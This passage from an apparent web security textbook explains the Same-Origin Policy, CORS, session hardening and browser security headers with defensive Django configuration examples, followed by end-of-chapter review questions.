| http://example.com/a | http://example.com/b    | Yes          | Same protocol, host, port |
| http://example.com   | https://example.com     | No           | Different protocol        |
| http://example.com   | http://api.example.com  | No           | Different host            |
| http://example.com   | http://example.com:8080 | No           | Different port            |

**Why SOP exists**

SOP prevents malicious websites from accessing sensitive data on other websites. Without SOP, a malicious site could read email from Gmail, scripts could access banking sessions, and private data could be stolen from any site the user is logged into.

**SOP restrictions and allowances**

SOP restricts AJAX/Fetch requests to different origins, reading cookies from different origins, accessing the DOM of different-origin iframes, and reading responses from different-origin images in canvas. SOP allows loading images, scripts, and CSS from different origins (CDNs), embedding iframes (but not accessing their content), and form submissions to different origins.

### 5.4.2 Cross-Origin Resource Sharing (CORS)

Cross-Origin Resource Sharing (CORS) is a mechanism that allows servers to specify who can access their resources from different origins. It is a controlled relaxation of the Same-Origin Policy, using HTTP headers to tell browsers which cross-origin requests are permitted. Modern applications frequently need cross-origin communication: frontend on `https://app.example.com` calling an API on `https://api.example.com`, single-page applications calling backend APIs, microservices architectures, and third-party API integrations.

**How CORS works**

_Simple requests_ (GET, HEAD, or POST with standard headers and content types) do not trigger a preflight check: the browser adds an `Origin` header, the server includes CORS headers in the response, and the browser checks whether the response allows the origin. _Preflight requests_ are sent for requests that do not meet "simple" criteria (methods other than GET/HEAD/POST, custom headers, non-standard content types, or requests with credentials). The browser sends an OPTIONS request asking what is allowed; the server responds with allowed methods, headers, and origins; and the browser proceeds or blocks accordingly.

**CORS headers**

_Table 5.4: CORS response headers._

| Header                             | Description                                                  |
| :--------------------------------- | :----------------------------------------------------------- |
| `Access-Control-Allow-Origin`      | Specifies which origins are allowed (`*` or specific origin) |
| `Access-Control-Allow-Methods`     | Allowed HTTP methods for the request                         |
| `Access-Control-Allow-Headers`     | Allowed headers in the actual request                        |
| `Access-Control-Allow-Credentials` | Whether cookies/auth can be included                         |
| `Access-Control-Expose-Headers`    | Headers that JavaScript can access                           |
| `Access-Control-Max-Age`           | How long preflight results can be cached                     |

_Table 5.5: CORS request headers._

| Header                           | Description                                |
| :------------------------------- | :----------------------------------------- |
| `Origin`                         | The origin making the request              |
| `Access-Control-Request-Method`  | Method for the actual request (preflight)  |
| `Access-Control-Request-Headers` | Headers for the actual request (preflight) |

When requests include credentials (cookies, HTTP authentication): `Access-Control-Allow-Origin` cannot be `*` and must be a specific origin; `Access-Control-Allow-Credentials` must be `true`; and the client must set `credentials: 'include'` (fetch) or `withCredentials: true` (XHR).

**CORS configuration in Django**

```python
# settings.py

# Install: pip install django-cors-headers

INSTALLED_APPS = [
    # ...
    'corsheaders',
]

MIDDLEWARE = [
    'corsheaders.middleware.CorsMiddleware',  # Should be placed before CommonMiddleware
    'django.middleware.common.CommonMiddleware',
    # ...
]

# Option 1: Allow specific origins
CORS_ALLOWED_ORIGINS = [
    'https://app.example.com',
    'https://admin.example.com',
]
```

_Listing 5.15: CORS configuration in Django using `django-cors-headers`._

**CORS best practices:** never use wildcard (`*`) with credentials (browsers do not allow this); whitelist specific origins in production; validate the `Origin` header if dynamically setting CORS headers; limit exposed headers to only those the frontend needs; set an appropriate `Max-Age` balancing reduced preflight requests with security updates; and do not rely solely on CORS, since it is a browser mechanism and does not protect against non-browser clients.

**CORS misconceptions**

CORS is not server-side protection—it is enforced by browsers; non-browser clients (curl, Postman, server-to-server requests) can make any request regardless of CORS. CORS does not prevent requests—the request still reaches the server and any server-side effects (such as database changes) still occur; CORS only prevents browsers from reading the response. CORS is not authentication—it determines which origins can read responses, not who is authenticated.

### 5.4.3 Session Hardening

Session security goes beyond setting cookie flags. Session hardening involves multiple layers of protection.

**Session ID security**

Session IDs must be generated using cryptographically secure random number generators; predictable session IDs can be guessed by attackers. Django uses the `secrets` module for this purpose. Session IDs should be at least 128 bits long to prevent brute-force guessing (Django's default is sufficiently long). Session IDs should never appear in URLs because URLs are logged in server logs, appear in browser history, can be leaked through `Referer` headers, and can be shared accidentally.

**Session lifecycle management**

After a user logs in, the session ID should be regenerated to prevent session fixation attacks. Django's `login()` function does this automatically:

```python
# views.py
from django.contrib.auth import login
from django.contrib.auth.forms import AuthenticationForm

def login_view(request):
    if request.method == 'POST':
        form = AuthenticationForm(request, data=request.POST)
        if form.is_valid():
            user = form.get_user()
            login(request, user)  # Django regenerates session ID automatically
            return redirect('home')
    return render(request, 'login.html', {'form': form})
```

_Listing 5.16: Django login view with automatic session ID regeneration._

Both idle timeout (session expires after inactivity) and absolute timeout (session expires after a maximum duration regardless of activity) should be implemented:

```python
# settings.py

# Idle timeout: Update session expiry on each request
SESSION_SAVE_EVERY_REQUEST = True

# Session age (can serve as absolute timeout if not updating)
SESSION_COOKIE_AGE = 86400  # 24 hours

# Expire session when browser closes
SESSION_EXPIRE_AT_BROWSER_CLOSE = True  # Optional
```

_Listing 5.17: Django session timeout configuration._

When users log out, the session must be completely invalidated on the server—not just the client cookie cleared:

```python
# views.py
from django.contrib.auth import logout

def logout_view(request):
    logout(request)  # Clears session data and regenerates session key
    return redirect('home')
```

_Listing 5.18: Django logout view with complete session invalidation._

Users should also be able to invalidate all active sessions, especially after password changes or suspected account compromise.

**Session binding**

Sessions can be bound to additional factors for added security. _IP address binding_ invalidates the session or requires re-authentication if the IP changes, though users behind proxies may share IPs and mobile users change IPs frequently. _User agent binding_ tracks the browser's User-Agent string; changes may indicate session theft, though user agents can be spoofed and browser updates may change them. Both should be used as supplementary factors, not sole protections.

### 5.4.4 Browser Security Headers

Modern browsers support several security headers that help protect against common attacks. Properly configured headers add an extra layer of defence.

**Content-Security-Policy (CSP)**

Content Security Policy controls which resources the browser can load and execute. The server sends a header specifying allowed sources for various resource types, and the browser enforces these restrictions. CSP is one of the most powerful defences against XSS.

_Table 5.6: Common CSP directives._

| Directive     | Purpose                                 |
| :------------ | :-------------------------------------- |
| `default-src` | Default fallback for all resource types |
| `script-src`  | Allowed sources for JavaScript          |
| `style-src`   | Allowed sources for CSS                 |
| `img-src`     | Allowed sources for images              |
| `connect-src` | Allowed sources for AJAX/WebSocket      |
| `font-src`    | Allowed sources for fonts               |
| `frame-src`   | Allowed sources for iframes             |
| `form-action` | Allowed targets for form submissions    |

```python
# settings.py (using django-csp package)

# Install: pip install django-csp

CSP_DEFAULT_SRC = ("'self'",)
CSP_SCRIPT_SRC = ("'self'", 'https://cdn.example.com')
CSP_STYLE_SRC = ("'self'", "'unsafe-inline'")
CSP_IMG_SRC = ("'self'", 'data:', 'https:')
```

_Listing 5.19: CSP configuration in Django using the `django-csp` package._

**X-Frame-Options**

This header prevents a page from being embedded in iframes on other sites, protecting against clickjacking attacks. Values include `DENY` (page cannot be displayed in any frame) and `SAMEORIGIN` (page can only be framed by same-origin pages).

```python
# settings.py
X_FRAME_OPTIONS = 'DENY'  # Django default is DENY
```

**X-Content-Type-Options**

This header prevents browsers from MIME-type sniffing, which can lead to security vulnerabilities.

```python
# settings.py
SECURE_CONTENT_TYPE_NOSNIFF = True
# Adds header: X-Content-Type-Options: nosniff
```

**Referrer-Policy**

Controls how much referrer information is included with requests.

_Table 5.7: Referrer-Policy values._

| Value                             | Behaviour                                                            |
| :-------------------------------- | :------------------------------------------------------------------- |
| `no-referrer`                     | No referrer information sent                                         |
| `same-origin`                     | Referrer sent only for same-origin requests                          |
| `strict-origin`                   | Only origin (no path) for cross-origin                               |
| `strict-origin-when-cross-origin` | Full URL for same-origin, origin only for cross-origin (recommended) |

```python
# settings.py
SECURE_REFERRER_POLICY = 'strict-origin-when-cross-origin'
```

**Permissions-Policy (formerly Feature-Policy)**

Controls which browser features can be used on the page:

```text
Permissions-Policy: geolocation=(), camera=(), microphone=()
```

This disables geolocation, camera, and microphone access for the page.

---

## Questions

1. Define Cross-Site Scripting (XSS). Differentiate between Stored XSS and Reflected XSS. Explain four potential impacts of XSS attacks on web applications. [2+2+4]

2. What is SQL Injection? Explain how SQL Injection attacks work with an example. Describe four preventive measures against SQL Injection in web applications. [2+2+4]

3. Define Cross-Site Request Forgery (CSRF). Explain how CSRF attacks exploit user sessions. Describe how Django's CSRF protection mechanism works with a code example. [2+3+3]

4. What is input validation? Differentiate between whitelist (allowlist) and blacklist (denylist) validation approaches. Explain why server-side validation is mandatory even when client-side validation is implemented. [2+3+3]

5. Define input sanitization. Explain the difference between input validation and input sanitization. Describe HTML encoding and its role in preventing XSS attacks. [2+3+3]

6. What is HTTPS? Explain the three key security properties provided by HTTPS (encryption, data integrity, and authentication). Describe how to configure Django to enforce HTTPS. [2+4+2]

7. Explain the purpose of the following cookie security attributes: Secure, HttpOnly, and SameSite. Write the Django settings to configure secure session cookies. [6+2]

8. What are environment variables? Explain why sensitive information like database passwords and API keys should be stored in environment variables instead of source code. Demonstrate how to use environment variables in Django settings. [2+4+2]

9. Differentiate between authentication and authorization. Explain why storing passwords in plain text is dangerous. Describe the concept of password hashing and its key properties. [2+2+4]

10. What is password salting? Explain why simple hash functions like MD5 are not suitable for password hashing. Compare any two modern password hashing algorithms (bcrypt, Argon2, PBKDF2, or scrypt). [2+3+3]

11. Explain session-based authentication and its working mechanism. Describe three session security concerns (session hijacking, session fixation, and session prediction) and their prevention methods. [4+4]

12. What is token-based authentication? Explain four advantages of token-based authentication over session-based authentication. Describe the token-based authentication flow. [2+4+2]

13. Define JSON Web Token (JWT). Explain the three components of a JWT (header, payload, and signature). Describe why the signature is important for JWT security. [2+4+2]

14. Differentiate between symmetric (HMAC) and asymmetric (RSA) JWT signing algorithms. Explain four security considerations when implementing JWT authentication. [4+4]

15. What are refresh tokens? Explain the problem that refresh tokens solve in token-based authentication. Describe four security measures for handling refresh tokens. [2+2+4]

16. Define Same-Origin Policy (SOP). Explain what constitutes "same origin" with examples. Describe what SOP restricts and what it allows in web browsers. [2+3+3]

17. What is Cross-Origin Resource Sharing (CORS)? Differentiate between simple requests and preflight requests. Explain four CORS response headers and their purposes. [2+2+4]

18. Explain session hardening techniques including: session ID regeneration after login, session timeout implementation, and session binding. Write Django configuration for implementing session timeouts. [6+2]

19. What is Content Security Policy (CSP)? Explain four CSP directives and their purposes. Describe how CSP helps prevent XSS attacks. [2+4+2]

20. Define the OWASP Top 10. List and briefly explain any four vulnerabilities from the OWASP Top 10 (2021 edition). Explain why developers should be aware of the OWASP Top 10. [2+4+2]

21. What is Multi-Factor Authentication (MFA)? Explain the three categories of authentication factors with examples. Describe how Time-Based One-Time Passwords (TOTP) work. [2+3+3]

22. Explain the following browser security headers: X-Frame-Options, X-Content-Type-Options, Referrer-Policy, and Permissions-Policy. Write Django settings to implement these security headers. [6+2]
